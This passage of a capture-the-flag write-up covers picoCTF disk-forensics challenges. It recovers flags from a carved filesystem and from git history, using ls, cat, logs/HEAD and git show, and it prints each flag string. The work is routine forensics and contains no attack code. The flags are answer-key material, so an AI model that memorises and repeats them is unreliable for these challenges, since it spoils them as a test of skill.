-rw-r--r-- 1 mq mq 85417472 Mar 17 11:23 128A200.xz
-rw-r--r-- 1 mq mq    55556 Mar 17 11:23 12A1C00
-rw-r--r-- 1 mq mq   211797 Mar 17 11:23 12A3600
-rw-r--r-- 1 mq mq     2749 Mar 17 11:23 12B1400
-rw-r--r-- 1 mq mq      292 Mar 17 11:23 12B1800
-rw-r--r-- 1 mq mq     4250 Mar 17 11:23 12B1A00
-rw-r--r-- 1 mq mq  1115760 Mar 17 11:23 12B2000
-rw-r--r-- 1 mq mq   861502 Mar 17 11:23 12DF200
-rw-r--r-- 1 mq mq   127153 Mar 17 11:23 12FB400
-rw-r--r-- 1 mq mq    48456 Mar 17 11:23 1304400
-rw-r--r-- 1 mq mq     3444 Mar 17 11:23 1306600
-rw-r--r-- 1 mq mq  2611500 Mar 17 11:23 131EC00
-rw-r--r-- 1 mq mq  3840257 Mar 17 11:23 13A5C00
-rw-r--r-- 1 mq mq   121008 Mar 17 11:23 13F6600
-rw-r--r-- 1 mq mq  1672180 Mar 17 11:23 13FB000
-rw-r--r-- 1 mq mq       55 Mar 17 11:23 dont-delete
```

Using `cat dont-delete` to read and get FLAG: `picoCTF{d3l_d0n7_h1d3_w3ll_fe34c2cb}`

## Foren-Git
In this challenge, I also use `binwalk` to get the structure of folder. Walking through then get into this place:
```bash
┌──(mq㉿mqngyn)-[~/…/home/ctf-player/Code/secrets]
└─$ ls -la
total 16
drwxr-xr-x 3 mq mq 4096 Mar 14 11:09 .
drwxr-xr-x 3 mq mq 4096 Mar 14 11:09 ..
drwxr-xr-x 7 mq mq 4096 Mar 14 11:09 .git
-rw-r--r-- 1 mq mq  104 Mar 14 11:09 note.txt
```
Then read the `note.txt`, and find somewhere:
```bash
┌──(mq㉿mqngyn)-[~/…/home/ctf-player/Code/secrets]
└─$ cat note.txt
The picoCTF flag format is 'picoCTF{}' where there is some leetspeak phrase in between the curly braces

┌──(mq㉿mqngyn)-[~/…/home/ctf-player/Code/secrets]
└─$ cd .git

┌──(mq㉿mqngyn)-[~/…/ctf-player/Code/secrets/.git]
└─$ ls -la
total 48
drwxr-xr-x 7 mq mq 4096 Mar 14 11:09 .
drwxr-xr-x 3 mq mq 4096 Mar 14 11:09 ..
-rw-r--r-- 1 mq mq   62 Mar 14 11:09 COMMIT_EDITMSG
-rw-r--r-- 1 mq mq   92 Mar 14 11:09 config
-rw-r--r-- 1 mq mq   73 Mar 14 11:09 description
-rw-r--r-- 1 mq mq   23 Mar 14 11:09 HEAD
drwxr-xr-x 2 mq mq 4096 Mar 14 11:09 hooks
-rw-r--r-- 1 mq mq  137 Mar 14 11:09 index
drwxr-xr-x 2 mq mq 4096 Mar 14 11:09 info
drwxr-xr-x 3 mq mq 4096 Mar 14 11:09 logs
drwxr-xr-x 5 mq mq 4096 Mar 14 11:09 objects
drwxr-xr-x 3 mq mq 4096 Mar 14 11:09 refs

┌──(mq㉿mqngyn)-[~/…/ctf-player/Code/secrets/.git]
└─$ cat COMMIT_EDITMSG
Wrap this phrase in the flag format: g17_1n_7h3_d15k_041217d8
```
So, now flag: `picoCTF{g17_1n_7h3_d15k_041217d8}`

## Foren-Git1
In this challenge, it is different from the previous one in the point that FLAG is removed from the git by checking `logs`
```bash
┌──(mq㉿mqngyn)-[~/…/Code/secrets/.git/logs]
└─$ cat HEAD
0000000000000000000000000000000000000000 177789af0b300e043ea8f54ea57d6cee352291ae ctf-player <ctf-player@example.com> 1763544005 +0000  commit (initial): Add flag
177789af0b300e043ea8f54ea57d6cee352291ae 5fb8194539c770a830b8ba089a50778c07072b03 ctf-player <ctf-player@example.com> 1763544005 +0000  commit: Remove flag
```
However, just use `git show` to show the object at the time of "Add flag"
```bash
┌──(mq㉿mqngyn)-[~/…/Code/secrets/.git/logs]
└─$ git show 177789af0b300e043ea8f54ea57d6cee352291ae
commit 177789af0b300e043ea8f54ea57d6cee352291ae
Author: ctf-player <ctf-player@example.com>
Date:   Wed Nov 19 09:20:05 2025 +0000

    Add flag

diff --git a/flag.txt b/flag.txt
new file mode 100644
index 0000000..f150f47
--- /dev/null
+++ b/flag.txt
@@ -0,0 +1 @@
+picoCTF{g17_r3m3mb3r5_d4ddf904}
\ No newline at end of file
```
The FLAG is: `picoCTF{g17_r3m3mb3r5_d4ddf904}`

## Foren-Git3
It is similar to the Foren-Git2, just show the commit at the time that the flag is remove or add
```bash
┌──(mq㉿mqngyn)-[~/…/Code/killer-chat-app/.git/logs]
└─$ cat HEAD
0000000000000000000000000000000000000000 2c0a9b2b15dce92f800393d5030c7454efc278ae ctf-player <ctf-player@example.com> 1763549240 +0000  commit (initial): Add netcat scripts
2c0a9b2b15dce92f800393d5030c7454efc278ae 26b809e0c41d8421f1126ed3a4eb06ad66e6d90a ctf-player <ctf-player@example.com> 1763549240 +0000  commit: Add video game chat log
26b809e0c41d8421f1126ed3a4eb06ad66e6d90a 5827632e046a80a1e0d7b4fc5c7800dd539baeaf ctf-player <ctf-player@example.com> 1763549240 +0000  commit: Add TV show chat log
5827632e046a80a1e0d7b4fc5c7800dd539baeaf e80b38b3322a5ba32ac07076ef5eeb4a59449875 ctf-player <ctf-player@example.com> 1763549240 +0000  commit: Add secret hideout chat log
e80b38b3322a5ba32ac07076ef5eeb4a59449875 2151ef0ccc15aed1ab88e1afdc7484aaeff211c4 ctf-player <ctf-player@example.com> 1763549240 +0000  commit: Remove secret hideout log
2151ef0ccc15aed1ab88e1afdc7484aaeff211c4 01533f718556a0e59f1467dae4fa462eed82c2a1 ctf-player <ctf-player@example.com> 1763549240 +0000  commit: Add random chat log

┌──(mq㉿mqngyn)-[~/…/Code/killer-chat-app/.git/logs]
└─$ git show e80b38b3322a5ba32ac07076ef5eeb4a59449875
commit e80b38b3322a5ba32ac07076ef5eeb4a59449875
Author: ctf-player <ctf-player@example.com>
Date:   Wed Nov 19 10:47:20 2025 +0000

    Add secret hideout chat log

diff --git a/logs/3.txt b/logs/3.txt
new file mode 100644
index 0000000..7178644
--- /dev/null
+++ b/logs/3.txt
@@ -0,0 +1,3 @@
+Rex: Meet at the old arcade basement for the secret hideout.
+Jay: Ask Rusty at the door and use password picoCTF{g17_r35cu3_16ac6bf3}.
+Rex: Bring the decoder map so we can plan the route.
```
The FLAG: `picoCTF{g17_r35cu3_16ac6bf3}`






